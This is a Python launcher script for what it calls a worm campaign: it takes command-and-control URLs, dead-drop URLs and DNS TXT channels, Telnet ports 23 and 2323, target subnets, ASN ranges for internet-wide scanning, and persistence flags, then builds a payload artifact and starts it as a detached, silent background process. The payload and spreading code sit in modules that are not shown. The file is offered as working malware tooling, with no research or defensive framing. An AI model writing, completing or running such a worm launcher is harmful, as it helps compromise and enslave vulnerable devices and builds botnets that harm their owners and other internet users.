#!/usr/bin/env python3
"""Seed a campaign: build an artifact and start it on the operator machine."""
import argparse
import hashlib
import os
import secrets
import shutil
import subprocess
import sys
import time

from . import agent, payload


def build_cfg(secret, campaign, c2, **over):
    cfg = {
        "id": campaign,
        "secret": secret.hex(),
        "c2": c2,
        "dd": over.get("dd") or [],
        "dns": over.get("dns") or "",
        "ports": over.get("ports") or "23,2323",
        "subnet": over.get("subnet") or "",
        "targets": over.get("targets") or "",
        "interval": int(over.get("interval") or 45),
        "spread_interval": int(over.get("spread_interval") or 900),
        "internet": int(over.get("internet") or 0),
        "asns": over.get("asns") or [],
        "persist": bool(over.get("persist")),
        "concurrency": int(over.get("concurrency") or 96),
    }
    return cfg


def launch(cfg, targets="", subnet="", once=False, wait=False, artifact_copy=""):
    artifact = payload.build(cfg)
    path = payload.write(artifact)
    if artifact_copy:
        os.makedirs(os.path.dirname(artifact_copy) or ".", exist_ok=True)
        shutil.copyfile(path, artifact_copy)
    site = "seed-%s-%s" % (agent.slug(os.uname().nodename, 20), agent.rnd(4))
    argv = [sys.executable, "-B", path, "--site", site]
    if targets:
        argv += ["--targets", targets]
    if subnet:
        argv += ["--subnet", subnet]
    if once:
        argv.append("--once")
    proc = subprocess.Popen(argv, start_new_session=True,
                            stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    if wait:
        proc.wait()
    return {
        "pid": proc.pid,
        "path": path,
        "site": site,
        "sha": hashlib.sha256(artifact).hexdigest(),
        "size": len(artifact),
        "log": os.path.join(agent.runtime_dir(), agent.log_path_name(site) + ".log"),
    }


def main(argv=None):
    parser = argparse.ArgumentParser(description="start a worm campaign")
    parser.add_argument("--c2", default="", help="comma separated C2 URLs")
    parser.add_argument("--secret", help="hex, reuse a running campaign")
    parser.add_argument("--campaign")
    parser.add_argument("--targets", default="")
    parser.add_argument("--subnet", default="")
    parser.add_argument("--ports", default="23,2323")
    parser.add_argument("--dd", default="", help="dead-drop URLs")
    parser.add_argument("--dns", default="", help="DNS suffix for TXT dead drop")
    parser.add_argument("--asns", default="", help="ASNs for internet sampling")
    parser.add_argument("--internet", type=int, default=0)
    parser.add_argument("--interval", type=int, default=45)
    parser.add_argument("--persist", action="store_true")
    parser.add_argument("--once", action="store_true")
    parser.add_argument("--wait", action="store_true")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--artifact-copy", default="")
    args = parser.parse_args(argv)
    secret = bytes.fromhex(args.secret) if args.secret else secrets.token_bytes(16)
    campaign = args.campaign or agent.campaign_id(secret)
    cfg = build_cfg(secret, campaign, [u for u in args.c2.split(",") if u],
                    dd=[u for u in args.dd.split(",") if u], dns=args.dns,
                    ports=args.ports, subnet=args.subnet, targets=args.targets,
                    interval=args.interval, persist=args.persist,
                    asns=[a for a in args.asns.split(",") if a],
                    internet=args.internet)
    if args.dry_run:
        artifact = payload.build(cfg)
        print(json_dump(artifact))
        return 0
    info = launch(cfg, args.targets, args.subnet, args.once, args.wait,
                  args.artifact_copy)
    print(f"campaign {campaign} secret {secret.hex()}")
    print(f"seed pid {info['pid']} artifact {info['path']}")
    print(f"sha256 {info['sha']} size {info['size']}")
    print(f"log {info['log']}")
    return 0


def json_dump(artifact):
    import json
    return json.dumps({
        "sha256": hashlib.sha256(artifact).hexdigest(),
        "size": len(artifact),
        "built": time.time(),
    })


if __name__ == "__main__":
    sys.exit(main())
